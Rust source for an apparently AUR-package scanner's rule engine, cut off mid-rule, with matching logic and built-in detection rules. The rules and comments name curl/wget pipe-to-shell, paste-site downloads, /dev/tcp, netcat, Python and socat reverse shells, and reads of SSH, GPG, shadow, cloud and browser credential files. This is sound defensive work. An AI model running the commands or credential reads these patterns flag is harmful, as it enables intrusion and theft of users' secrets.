//! Rule engine for pattern-based security detection

mod loader;

pub use loader::RuleLoader;

use crate::error::Result;
use crate::resolve::resolve_variables;
use crate::textutil::{
    deobfuscate, logical_lines, QUOTE_SPLIT_PATTERN, SHELLS, SHELL_LAUNCHER, SHELL_PATH,
};
use crate::types::{Category, FileType, Severity};
use regex::{Regex, RegexBuilder};
use serde::Deserialize;
use std::collections::HashMap;
use std::path::Path;

/// A security detection rule (pattern-based). Community rule files use this
/// shape; `file_types`/`patterns` default to empty so a rule file is concise.
#[derive(Debug, Clone, Deserialize)]
pub struct Rule {
    /// Unique identifier (e.g., "DLE-001")
    pub id: String,
    /// Human-readable name
    pub name: String,
    /// Detailed description
    pub description: String,
    /// Severity level
    pub severity: Severity,
    /// Category of the rule
    pub category: Category,
    /// Patterns to match
    #[serde(default)]
    pub patterns: Vec<Pattern>,
    /// File types this rule applies to. Defaults to PKGBUILD + install script
    /// rather than empty: a rule indexed under no file type is silently never
    /// matched, so a community rule that omits `file_types` would be inert.
    #[serde(default = "default_file_types")]
    pub file_types: Vec<FileType>,
    /// Recommendation for fixing
    pub recommendation: String,
    /// CWE ID if applicable
    #[serde(default)]
    pub cwe_id: Option<String>,
    /// Whether this rule is enabled
    #[serde(default = "default_true")]
    pub enabled: bool,
    /// Opt out of the case-insensitive default for this rule's regex patterns.
    /// Rules are compiled `(?i)` by default (audit HI-6) so trivial case variation
    /// (`CURL`, `Wget`) cannot evade them; set this `true` for rules keyed on
    /// canonical casing -- environment-variable NAMEs (case-sensitive in bash),
    /// base64/base32 alphabets, or `\xHH` hex assembly -- where folding the case
    /// would over-match. A single span can instead opt out inline with `(?-i:…)`.
    #[serde(default)]
    pub case_sensitive: bool,
}

fn default_true() -> bool {
    true
}

/// Default file types for a rule that does not specify them. Empty would make
/// the rule inert (it is indexed per file type), so default to the two types
/// every scan looks at.
fn default_file_types() -> Vec<FileType> {
    vec![FileType::Pkgbuild, FileType::InstallScript]
}

/// Pattern type for matching
#[derive(Debug, Clone, Deserialize)]
#[serde(tag = "type", rename_all = "snake_case")]
pub enum Pattern {
    /// Regular expression pattern
    Regex { pattern: String },
    /// Literal string match
    Literal {
        text: String,
        #[serde(default)]
        case_sensitive: bool,
    },
    /// Function name pattern
    Function {
        name: String,
        #[serde(default)]
        body_pattern: Option<String>,
    },
    /// Variable value pattern
    Variable {
        name: String,
        #[serde(default)]
        value_pattern: Option<String>,
    },
}

/// A compiled rule with pre-compiled regex patterns
pub struct CompiledRule {
    /// Original rule definition
    pub rule: Rule,
    /// Compiled regex patterns
    pub compiled_patterns: Vec<CompiledPattern>,
}

/// A compiled pattern ready for matching
#[derive(Clone)]
pub enum CompiledPattern {
    Regex(Regex),
    Literal {
        text: String,
        case_sensitive: bool,
    },
    Function {
        name: Regex,
        body_pattern: Option<Regex>,
    },
    Variable {
        name: String,
        value_pattern: Option<Regex>,
    },
}

/// Compile a rule regex with safe defaults.
///
/// * Case-insensitive UNLESS the owning rule opted out (`case_sensitive`), so
///   trivial case variation (`CURL`, `Xmrig`) cannot evade a rule. A single span
///   can instead opt out inline with `(?-i:...)` (e.g. a Base58 address class).
/// * Explicit size/DFA limits: rule patterns can come from filesystem
///   `rules.d` files, so bound compiled-program and DFA memory rather than
///   trusting every author.
fn compile_regex(pattern: &str, case_sensitive: bool) -> Result<Regex> {
    RegexBuilder::new(pattern)
        .case_insensitive(!case_sensitive)
        .size_limit(4 * 1024 * 1024)
        .dfa_size_limit(16 * 1024 * 1024)
        .build()
        .map_err(Into::into)
}

impl CompiledPattern {
    /// Compile a pattern. `case_sensitive` is the owning rule's opt-out flag: when
    /// `false` (the default) regex patterns compile case-insensitively (audit
    /// HI-6). `Pattern::Literal` carries its own per-pattern `case_sensitive`.
    pub fn compile(pattern: &Pattern, case_sensitive: bool) -> Result<Self> {
        match pattern {
            Pattern::Regex { pattern } => {
                let re = compile_regex(pattern, case_sensitive)?;
                Ok(CompiledPattern::Regex(re))
            }
            Pattern::Literal {
                text,
                case_sensitive,
            } => Ok(CompiledPattern::Literal {
                text: text.clone(),
                case_sensitive: *case_sensitive,
            }),
            Pattern::Function { name, body_pattern } => {
                let name_re = compile_regex(name, case_sensitive)?;
                let body_re = body_pattern
                    .as_ref()
                    .map(|p| compile_regex(p, case_sensitive))
                    .transpose()?;
                Ok(CompiledPattern::Function {
                    name: name_re,
                    body_pattern: body_re,
                })
            }
            Pattern::Variable {
                name,
                value_pattern,
            } => {
                let value_re = value_pattern
                    .as_ref()
                    .map(|p| compile_regex(p, case_sensitive))
                    .transpose()?;
                Ok(CompiledPattern::Variable {
                    name: name.clone(),
                    value_pattern: value_re,
                })
            }
        }
    }
}

/// A match result from the rule engine
#[derive(Debug, Clone)]
pub struct RuleMatch {
    /// The rule that matched
    pub rule_id: String,
    /// Line number where the match occurred
    pub line: usize,
    /// Column where the match started
    pub column: usize,
    /// The matched text
    pub matched_text: String,
    /// Context around the match
    pub context: String,
}

/// Rule engine for loading and matching rules
pub struct RuleEngine {
    /// Compiled rules organized by file type
    rules_by_type: HashMap<FileType, Vec<CompiledRule>>,
    /// All rules indexed by ID
    rules_by_id: HashMap<String, CompiledRule>,
}

impl RuleEngine {
    /// Create a new empty rule engine
    pub fn new() -> Self {
        Self {
            rules_by_type: HashMap::new(),
            rules_by_id: HashMap::new(),
        }
    }

    /// Load rules from a directory containing TOML files
    pub fn load_rules_from_dir(&mut self, dir: &Path) -> Result<()> {
        let loader = RuleLoader::new();
        let rules = loader.load_from_directory(dir)?;

        for rule in rules {
            self.add_rule(rule)?;
        }

        Ok(())
    }

    /// Add a single rule to the engine
    pub fn add_rule(&mut self, rule: Rule) -> Result<()> {
        if !rule.enabled {
            return Ok(());
        }

        let mut compiled_patterns = Vec::new();
        for pattern in &rule.patterns {
            compiled_patterns.push(CompiledPattern::compile(pattern, rule.case_sensitive)?);
        }

        let compiled = CompiledRule {
            rule: rule.clone(),
            compiled_patterns,
        };

        // Index by file type
        for file_type in &rule.file_types {
            self.rules_by_type
                .entry(*file_type)
                .or_default()
                .push(CompiledRule {
                    rule: rule.clone(),
                    compiled_patterns: compiled.compiled_patterns.clone(),
                });
        }

        // Index by ID
        self.rules_by_id.insert(rule.id.clone(), compiled);

        Ok(())
    }

    /// Add built-in rules
    ///
    /// A single rule with a malformed pattern must never silently disable the
    /// rest of the built-in ruleset (a missed detection is a security failure),
    /// so a rule that fails to compile is skipped with a warning rather than
    /// aborting the whole load.
    pub fn add_builtin_rules(&mut self) -> Result<()> {
        let builtin_rules = get_builtin_rules();
        for rule in builtin_rules {
            let rule_id = rule.id.clone();
            if let Err(e) = self.add_rule(rule) {
                tracing::warn!("skipping built-in rule {rule_id}: failed to compile: {e}");
            }
        }
        Ok(())
    }

    /// Match content against all rules for a file type
    pub fn match_content(&self, content: &str, file_type: FileType) -> Vec<RuleMatch> {
        let mut matches = Vec::new();

        let rules = match self.rules_by_type.get(&file_type) {
            Some(r) => r,
            None => return matches,
        };

        // Work on *logical* lines: bash backslash-newline continuations are
        // spliced back together so a payload split across physical lines
        // (`curl evil \`<nl>`| sh`) cannot evade a single-line rule. Each entry
        // carries the originating physical line number for reporting.
        let lines: Vec<(usize, String)> = logical_lines(content);
        let line_strs: Vec<&str> = lines.iter().map(|(_, s)| s.as_str()).collect();
        // De-obfuscated variant per line: ANSI-C quoting (`$'\x63'`) decoded and
        // adjacent-quote word-splitting (`"b"'u''n'`) collapsed, so a payload
        // hidden to dodge literal matching is still seen by every rule (e.g. an
        // obfuscated `bun add` fires ATOMIC-002). `None` for un-obfuscated lines,
        // so ordinary quoted strings are not re-matched.
        let deobf: Vec<Option<String>> = lines.iter().map(|(_, s)| deobfuscate(s)).collect();
        // Variable-resolution variant (the static taint pass, audit HI-6): a
        // payload hidden behind a shell variable (`x=curl; $x …| sh`,
        // `c=$(printf '\x63url'); $c`) evades token matching. `resolve_variables`
        // substitutes statically-evident assignments and is line-count-preserving,
        // so the resolved logical line sits on its start physical line and aligns
        // with `lines` by that line number. Like de-obfuscation it is matched *in
        // addition to* the raw line, so it can only ADD a finding, never suppress.
        let resolved_full = resolve_variables(content);
        let resolved_phys: Vec<&str> = resolved_full.lines().collect();
        let resolved: Vec<Option<String>> = lines
            .iter()
            .map(|(phys, raw)| {
                resolved_phys.get(phys.saturating_sub(1)).and_then(|r| {
                    (*r != raw.as_str() && !r.trim().is_empty()).then(|| (*r).to_string())
                })
            })
            .collect();
        // Lines that are informational text printed to the user (the body of a
        // pure-printer heredoc, e.g. a `cat <<EOF` post_install message) are not
        // executed, so low-risk path-presence rules must not match them. A
        // heredoc fed to an interpreter, or redirected to a file, is still code.
        let informational = informational_lines(&line_strs);

        for compiled in rules {
            for (idx, (phys_line, line)) in lines.iter().enumerate() {
                // Skip pure comment lines and printed heredoc bodies. A heredoc
                // is only marked informational when it is fed to a pure printer
                // (cat/echo/printf) and not piped/redirected; a heredoc fed to an
                // interpreter (`bash <<EOF`) is NOT informational and is scanned
                // here, so executable payloads hidden in a heredoc are caught.
                let trimmed = line.trim();
                if trimmed.starts_with('#') || informational[idx] {
                    continue;
                }

                for pattern in &compiled.compiled_patterns {
                    // Try the raw line, then its de-obfuscated form, then its
                    // variable-resolved form. Each variant is matched independently
                    // and can only ADD a finding; the first hit per pattern wins.
                    if let Some(m) = self.match_pattern(pattern, line, &compiled.rule) {
                        matches.push(RuleMatch {
                            rule_id: compiled.rule.id.clone(),
                            line: *phys_line,
                            column: m.0,
                            matched_text: m.1,
                            context: line.clone(),
                        });
                        continue;
                    }
                    // Raw line didn't match, but its de-obfuscated form might.
                    if let Some(decoded) = &deobf[idx] {
                        if let Some(m) = self.match_pattern(pattern, decoded, &compiled.rule) {
                            matches.push(RuleMatch {
                                rule_id: compiled.rule.id.clone(),
                                line: *phys_line,
                                column: m.0,
                                matched_text: m.1,
                                context: format!("{line}    [de-obfuscated → {decoded}]"),
                            });
                            continue;
                        }
                    }
                    // …or its variable-resolved form (a command hidden behind `$x`).
                    if let Some(resolved_line) = &resolved[idx] {
                        if let Some(m) = self.match_pattern(pattern, resolved_line, &compiled.rule)
                        {
                            matches.push(RuleMatch {
                                rule_id: compiled.rule.id.clone(),
                                line: *phys_line,
                                column: m.0,
                                matched_text: m.1,
                                context: format!("{line}    [resolved → {resolved_line}]"),
                            });
                        }
                    }
                }
            }
        }

        matches
    }

    /// Match a single pattern against a line
    fn match_pattern(
        &self,
        pattern: &CompiledPattern,
        line: &str,
        _rule: &Rule,
    ) -> Option<(usize, String)> {
        match pattern {
            CompiledPattern::Regex(re) => re
                .find(line)
                .map(|m| (m.start() + 1, m.as_str().to_string())),
            CompiledPattern::Literal {
                text,
                case_sensitive,
            } => {
                let found = if *case_sensitive {
                    line.find(text)
                } else {
                    line.to_lowercase().find(&text.to_lowercase())
                };
                found.map(|pos| (pos + 1, text.clone()))
            }
            _ => None, // Function and Variable patterns need different handling
        }
    }

    /// Get a rule by ID
    pub fn get_rule(&self, id: &str) -> Option<&Rule> {
        self.rules_by_id.get(id).map(|c| &c.rule)
    }

    /// Get count of loaded rules
    pub fn rule_count(&self) -> usize {
        self.rules_by_id.len()
    }
}

impl Default for RuleEngine {
    fn default() -> Self {
        let mut engine = Self::new();
        let _ = engine.add_builtin_rules();
        // Load community rule files so user-contributed detections actually run
        // (the same directories the catalog indexes). A malformed file warns and
        // is skipped; it never breaks the engine.
        for dir in user_rule_dirs() {
            if dir.is_dir() {
                if let Err(e) = engine.load_rules_from_dir(&dir) {
                    tracing::warn!(
                        "failed to load community rules from {}: {}",
                        dir.display(),
                        e
                    );
                }
            }
        }
        engine
    }
}

/// Standard directories users/distros can drop community rule TOML files into.
pub fn user_rule_dirs() -> Vec<std::path::PathBuf> {
    let mut dirs = vec![
        std::path::PathBuf::from("/usr/share/aur-scanner/rules.d"),
        std::path::PathBuf::from("/etc/aur-scanner/rules.d"),
    ];
    if let Some(cfg) = dirs::config_dir() {
        dirs.push(cfg.join("aur-scanner/rules.d"));
    }
    dirs
}

/// Flag each line that is printed text rather than executed code -- the body of
/// a non-redirected heredoc, or a single-line pure message print (`echo`/`note`/
/// `msg "..."`) -- so path/string-presence rules don't match user-facing
/// messages. (E.g. a `.install` that says `note "put flags in ~/.config/x"` must
/// not trip the "hidden file in home" rule: it mentions a path, it doesn't write
/// one. This was a real false positive on google-chrome / vscode.)
///
/// `pub(crate)` so structural analyzers can share the exact same pre-filter: the
/// privilege analyzer routes function bodies through it so a printed
/// `sudo`/`setcap`/`sudoers` message or a documentation heredoc cannot raise a
/// Critical false positive (defect #5).
pub(crate) fn informational_lines(lines: &[&str]) -> Vec<bool> {
    let mut flags = vec![false; lines.len()];
    let mut terminator: Option<String> = None;
    for (i, line) in lines.iter().enumerate() {
        if let Some(delim) = &terminator {
            flags[i] = true; // inside a printed heredoc body
            if line.trim() == delim.as_str() {
                terminator = None;
            }
            continue;
        }
        if let Some(delim) = heredoc_message_delim(line) {
            terminator = Some(delim);
        } else if is_pure_message_print(line) {
            flags[i] = true;
        }
    }
    flags
}

/// Whether `line` is a single-line message print whose argument is just text the
/// user sees -- it cannot run another command or write a file, so a path/string
/// it mentions is a mention, not an action.
///
/// Conservative on purpose: the command must be a known printer AND the line
/// must contain no redirection, pipe, command substitution, or command chaining
/// (any of which could execute or write). `echo x > ~/.bashrc`, `echo "$(curl
/// evil)"`, and `echo x | sh` therefore are NOT treated as inert.
fn is_pure_message_print(line: &str) -> bool {
    let t = line.trim();
    let cmd = t.split([' ', '\t']).next().unwrap_or("");
    const PRINTERS: &[&str] = &[
        "echo", "printf", "print", "note", "msg", "msg2", "warning", "plain", "error",
    ];
    if !PRINTERS.contains(&cmd) {
        return false;
    }
    // Anything that could redirect, pipe, substitute, or chain a command means
    // the line is not a pure print -- scan it. Quote-aware: a `;`/`|`/`&`/`>`
    // *inside* the quoted message is literal text, not an operator (the real FP
    // `echo "see ~/.config; then ..."`); command substitution (`$(`/backtick)
    // still counts inside double quotes, where the shell executes it.
    !has_executable_operator(t)
}

/// Whether `t` contains a shell metacharacter that could chain, redirect, or
/// execute another command -- accounting for quoting:
///   * `;` `|` `&` `>` are operators only when UNQUOTED (literal inside both
///     `'...'` and `"..."`).
///   * `$(` and backtick are command substitution: the shell runs them when
///     unquoted OR inside double quotes, and treats them literally only inside
///     single quotes.
///
/// A backslash escapes the next byte when unquoted or inside double quotes (it
/// is literal inside single quotes). Conservative: anything it does not model as
/// safely-quoted falls through to "is an operator" so we scan rather than trust.
fn has_executable_operator(t: &str) -> bool {
    let b = t.as_bytes();
    let (mut i, mut sq, mut dq) = (0usize, false, false);
    while i < b.len() {
        let c = b[i];
        if sq {
            // Inside single quotes everything is literal until the closing `'`.
            if c == b'\'' {
                sq = false;
            }
            i += 1;
            continue;
        }
        if dq {
            // Inside double quotes only command substitution executes.
            match c {
                b'\\' => i += 2,
                b'"' => {
                    dq = false;
                    i += 1;
                }
                b'`' => return true,
                b'$' if b.get(i + 1) == Some(&b'(') => return true,
                _ => i += 1,
            }
            continue;
        }
        // Unquoted.
        match c {
            b'\\' => i += 2,
            b'\'' => {
                sq = true;
                i += 1;
            }
            b'"' => {
                dq = true;
                i += 1;
            }
            b';' | b'|' | b'&' | b'>' | b'`' => return true,
            b'$' if b.get(i + 1) == Some(&b'(') => return true,
            _ => i += 1,
        }
    }
    false
}

/// If `line` opens a heredoc that just prints a message (no redirection to a
/// file), return its terminator delimiter. Redirected heredocs write content
/// somewhere and must still be scanned, so they return `None`.
fn heredoc_message_delim(line: &str) -> Option<String> {
    let pos = line.find("<<")?;
    let rest = line[pos + 2..]
        .strip_prefix('-')
        .unwrap_or(&line[pos + 2..])
        .trim_start();
    let bytes = rest.as_bytes();
    let quote = match bytes.first() {
        Some(&b'"') | Some(&b'\'') => Some(bytes[0]),
        _ => None,
    };
    let mut i = if quote.is_some() { 1 } else { 0 };
    let start = i;
    while i < bytes.len() {
        let c = bytes[i];
        match quote {
            Some(q) if c == q => break,
            Some(_) => i += 1,
            None if c.is_ascii_alphanumeric() || c == b'_' => i += 1,
            None => break,
        }
    }
    if i == start {
        return None;
    }
    let delim = &rest[start..i];
    // `$((x << 2))` is an arithmetic shift, not a heredoc.
    if quote.is_none() && delim.as_bytes()[0].is_ascii_digit() {
        return None;
    }
    // Redirected to a file (`> f`, `>> f`, `| tee f`)? Then it writes content
    // and the body must be scanned.
    let redirected = line.contains(">>")
        || line[..pos].contains('>')
        || rest[i..].contains('>')
        || line.contains("tee ");
    if redirected {
        return None;
    }
    // Only treat the body as printed-not-executed when the consuming command is
    // a pure printer (cat/echo/printf) AND the heredoc is not piped into another
    // command. A heredoc fed to an interpreter -- `bash <<EOF`, `python <<EOF`,
    // `ssh host <<EOF`, `cat <<EOF | bash` -- runs its body, so it must be
    // scanned. When unsure, do NOT suppress (fail toward scanning).
    let before = &line[..pos];
    let last_command = before.rsplit([';', '|', '&', '(']).next().unwrap_or(before);
    let is_pure_printer = last_command
        .split_whitespace()
        .next()
        .map(|cmd| matches!(cmd, "cat" | "echo" | "printf"))
        .unwrap_or(false);
    // A pipe anywhere on the opener means the body may be fed to a command.
    let piped = line.contains('|');
    if !is_pure_printer || piped {
        return None;
    }
    Some(delim.to_string())
}

/// Get built-in security rules (pattern-based). Public so the catalog can
/// index them as the single source of truth.
pub fn get_builtin_rules() -> Vec<Rule> {
    vec![
        // ============================================================
        // CRITICAL: Download and Execute (from real-world attacks)
        // ============================================================
        Rule {
            id: "DLE-001".to_string(),
            name: "Curl pipe to shell".to_string(),
            description: "Downloading and executing remote scripts is extremely dangerous. Used in 2018 xeactor attack.".to_string(),
            severity: Severity::Critical,
            category: Category::CommandInjection,
            patterns: vec![Pattern::Regex {
                pattern: format!(r"curl\s+[^|]+\|\s*{SHELL_LAUNCHER}{SHELL_PATH}\b{SHELLS}\b"),
            }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Download scripts first, review them, then execute".to_string(),
            cwe_id: Some("CWE-94".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "DLE-002".to_string(),
            name: "Wget pipe to shell".to_string(),
            description: "Downloading and executing remote scripts via wget".to_string(),
            severity: Severity::Critical,
            category: Category::CommandInjection,
            patterns: vec![Pattern::Regex {
                pattern: format!(r"wget\s+[^|]+\|\s*{SHELL_LAUNCHER}{SHELL_PATH}\b{SHELLS}\b"),
            }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Download scripts first, review them, then execute".to_string(),
            cwe_id: Some("CWE-94".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "DLE-003".to_string(),
            name: "Curl output executed".to_string(),
            description: "Curl output saved and executed - common malware pattern".to_string(),
            severity: Severity::Critical,
            category: Category::CommandInjection,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"curl\s+.*-o\s+[^\s]+\s*&&.*\b(ba)?sh\s+".to_string(),
                },
                Pattern::Regex {
                    pattern: r"curl\s+.*-O\s+.*&&.*\./".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Review downloaded scripts before execution".to_string(),
            cwe_id: Some("CWE-94".to_string()),
            enabled: true,
            case_sensitive: false,
        },

        // ============================================================
        // CRITICAL: Pastebin downloads (2018 xeactor attack vector)
        // ============================================================
        Rule {
            id: "PASTE-001".to_string(),
            name: "Pastebin download".to_string(),
            description: "Downloading from paste sites is a common malware technique. Used in 2018 xeactor attack via ptpb.pw".to_string(),
            severity: Severity::Critical,
            category: Category::MaliciousCode,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"(curl|wget)\s+.*(pastebin\.com|paste\.ee|ptpb\.pw|ix\.io|dpaste|hastebin|privatebin|ghostbin|rentry\.co)".to_string(),
                },
                Pattern::Regex {
                    pattern: r"https?://(pastebin\.com|paste\.ee|ptpb\.pw|ix\.io|dpaste|hastebin\.com|privatebin|ghostbin\.co|rentry\.co)/".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Never download code from paste sites - this is a major red flag".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },

        // ============================================================
        // CRITICAL: Reverse Shells
        // ============================================================
        Rule {
            id: "SHELL-001".to_string(),
            name: "Bash reverse shell".to_string(),
            description: "Pattern indicates a bash reverse shell connection".to_string(),
            severity: Severity::Critical,
            category: Category::MaliciousCode,
            patterns: vec![Pattern::Regex {
                // Any /dev/tcp or /dev/udp host/port -- hostname, IPv4, IPv6, or
                // hex/decimal IP -- is a reverse-shell channel. The old rule only
                // matched dotted-quad IPv4 and missed `/dev/tcp/evil.com/4444`,
                // `/dev/tcp/0x7f000001/4444`, IPv6, etc.
                pattern: r"/dev/(tcp|udp)/[^\s/]+/[^\s/]+".to_string(),
            }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Remove reverse shell code immediately".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "SHELL-002".to_string(),
            name: "Netcat reverse shell".to_string(),
            description: "Netcat with execute flag indicates reverse shell".to_string(),
            severity: Severity::Critical,
            category: Category::MaliciousCode,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"nc\s+.*-e\s+".to_string(),
                },
                Pattern::Regex {
                    pattern: r"ncat\s+.*-e\s+".to_string(),
                },
                Pattern::Regex {
                    pattern: r"nc\s+.*-c\s+".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Remove reverse shell code immediately".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "SHELL-003".to_string(),
            name: "Python reverse shell".to_string(),
            description: "Python socket connection pattern indicates reverse shell".to_string(),
            severity: Severity::Critical,
            category: Category::MaliciousCode,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"python.*socket.*connect".to_string(),
                },
                Pattern::Regex {
                    pattern: r"python.*-c.*import\s+socket".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Remove reverse shell code immediately".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "SHELL-004".to_string(),
            name: "Socat shell".to_string(),
            description: "Socat can be used for reverse shells".to_string(),
            severity: Severity::Critical,
            category: Category::MaliciousCode,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"socat\s+.*EXEC:".to_string(),
                },
                Pattern::Regex {
                    pattern: r"socat\s+.*TCP:".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Socat TCP connections are suspicious in build scripts".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },

        // ============================================================
        // CRITICAL: Credential Theft
        // ============================================================
        Rule {
            id: "CRED-001".to_string(),
            name: "SSH key access".to_string(),
            description: "Accessing SSH private keys during build/install".to_string(),
            severity: Severity::Critical,
            category: Category::CredentialTheft,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"~/\.ssh/".to_string(),
                },
                Pattern::Regex {
                    pattern: r"\$HOME/\.ssh/".to_string(),
                },
                Pattern::Regex {
                    pattern: r"/home/[^/]+/\.ssh/".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Package should never access user SSH keys".to_string(),
            cwe_id: Some("CWE-522".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "CRED-002".to_string(),
            name: "GPG key access".to_string(),
            description: "Accessing GPG keyring during build/install".to_string(),
            severity: Severity::Critical,
            category: Category::CredentialTheft,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"~/\.gnupg/".to_string(),
                },
                Pattern::Regex {
                    pattern: r"\$HOME/\.gnupg/".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Package should never access user GPG keys".to_string(),
            cwe_id: Some("CWE-522".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "CRED-003".to_string(),
            name: "Password file access".to_string(),
            description: "Accessing password files or credential stores".to_string(),
            severity: Severity::Critical,
            category: Category::CredentialTheft,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"/etc/shadow".to_string(),
                },
                Pattern::Regex {
                    pattern: r"\.password-store".to_string(),
                },
                Pattern::Regex {
                    pattern: r"\.netrc".to_string(),
                },
                Pattern::Regex {
                    pattern: r"\.aws/credentials".to_string(),
                },
                Pattern::Regex {
                    pattern: r"\.kube/config".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Package should never access credential stores".to_string(),
            cwe_id: Some("CWE-522".to_string()),
            enabled: true,
            case_sensitive: false,
        },

        // ============================================================
        // CRITICAL: Browser Data Theft
        // ============================================================
        Rule {
            id: "BROWSER-001".to_string(),
            name: "Browser profile access".to_string(),
            description: "Accessing browser profiles may indicate credential theft".to_string(),
            severity: Severity::Critical,
            category: Category::CredentialTheft,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"\.mozilla/firefox".to_string(),
                },
                Pattern::Regex {
                    pattern: r"\.config/google-chrome".to_string(),
                },
                Pattern::Regex {
                    pattern: r"\.config/chromium".to_string(),
                },
                Pattern::Regex {
                    pattern: r"\.config/BraveSoftware".to_string(),
                },
                Pattern::Regex {
                    pattern: r"\.librewolf".to_string(),
                },
                Pattern::Regex {
                    pattern: r"\.zen".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Package should never access browser profiles".to_string(),
            cwe_id: Some("CWE-522".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "BROWSER-002".to_string(),
            name: "Browser database access".to_string(),
            description: "Accessing browser SQLite databases (passwords, cookies, history)".to_string(),
            severity: Severity::Critical,
            category: Category::CredentialTheft,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"logins\.json".to_string(),
                },
                Pattern::Regex {
                    pattern: r"Login Data".to_string(),
                },
                Pattern::Regex {
                    pattern: r"cookies\.sqlite".to_string(),
                },
                Pattern::Regex {
                    pattern: r"places\.sqlite".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Package should never access browser databases".to_string(),
            cwe_id: Some("CWE-522".to_string()),
            enabled: true,
            case_sensitive: false,
        },

        // NOTE: privilege escalation (PRIV-001..006: sudo, SUID/SGID, sudoers,
        // capabilities, kernel modules, install-hook sudo) is owned by the
        // privilege analyzer (privilege.rs), which is function-aware. It is not
        // duplicated as pattern rules, to keep each finding ID single-owner.

        // ============================================================
        // CRITICAL: Install Script Execution (CHAOS RAT attack vector)
        // ============================================================
        Rule {
            id: "INSTALL-001".to_string(),
            name: "Python execution in install script".to_string(),
            description: "Executing Python in post_install is suspicious. Used in July 2025 CHAOS RAT attack.".to_string(),
            severity: Severity::Critical,
            category: Category::MaliciousCode,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"\bpython[23]?\s+".to_string(),
                },
                Pattern::Regex {
                    pattern: r"python\s+-c".to_string(),
                },
            ],
            file_types: vec![FileType::InstallScript],
            recommendation: "Install scripts should not execute Python code".to_string(),
            cwe_id: Some("CWE-94".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "INSTALL-002".to_string(),
            name: "Binary execution in install script".to_string(),
            description: "Executing binaries from /opt or package directories during install".to_string(),
            severity: Severity::High,
            category: Category::MaliciousCode,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"/opt/[^/]+/[^/]+\.(py|sh|bin)".to_string(),
                },
                // A relative script/binary run in COMMAND position with a
                // dropped-payload extension. Requiring command position removes
                // the `cd ./build` argument false positive; requiring an
                // executable extension removes the `./configure` autotools false
                // positive (an extensionless build script). Dropped payloads
                // (`./payload.sh`, `./x/y.bin`) still match (defect #10). An
                // extensionless `./name` is intentionally not flagged here
                // because it is indistinguishable from `./configure`; the
                // campaign payload vectors are covered by INSTALL-001/003/004,
                // HIDDEN-003 and the ATOMIC rules.
                Pattern::Regex {
                    pattern: r"(?:^|[;&|]\s*)\./[\w./-]*\.(?:sh|bash|bin|run|elf|out|py|pl|rb|php)\b"
                        .to_string(),
                },
            ],
            file_types: vec![FileType::InstallScript],
            recommendation: "Review any binary execution during installation".to_string(),
            cwe_id: Some("CWE-94".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "INSTALL-003".to_string(),
            name: "Network access in install script".to_string(),
            description: "Install scripts should not make network connections".to_string(),
            severity: Severity::Critical,
            category: Category::NetworkSecurity,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"\b(curl|wget|aria2c|axel)\b".to_string(),
                },
            ],
            file_types: vec![FileType::InstallScript],
            recommendation: "Install scripts should never download additional content".to_string(),
            cwe_id: Some("CWE-494".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "INSTALL-004".to_string(),
            name: "Language package manager invoked in install hook".to_string(),
            description: "An install scriptlet invokes a language package manager to fetch/install packages. Installing a package runs its arbitrary build/lifecycle scripts (preinstall, build.rs, setup.py, go generate, ...) at install time -- a remote code execution vector. The June 2026 Atomic Arch campaign used `npm install` this way (see ATOMIC-002); the same applies to pip, poetry, uv, pdm, cargo, go, gem, composer, conda, deno, and others.".to_string(),
            severity: Severity::Critical,
            category: Category::MaliciousCode,
            patterns: vec![
                Pattern::Regex { pattern: r"\b(pip[23]?|pipx)\s+install\b".to_string() },
                Pattern::Regex { pattern: r"\bpoetry\s+(add|install)\b".to_string() },
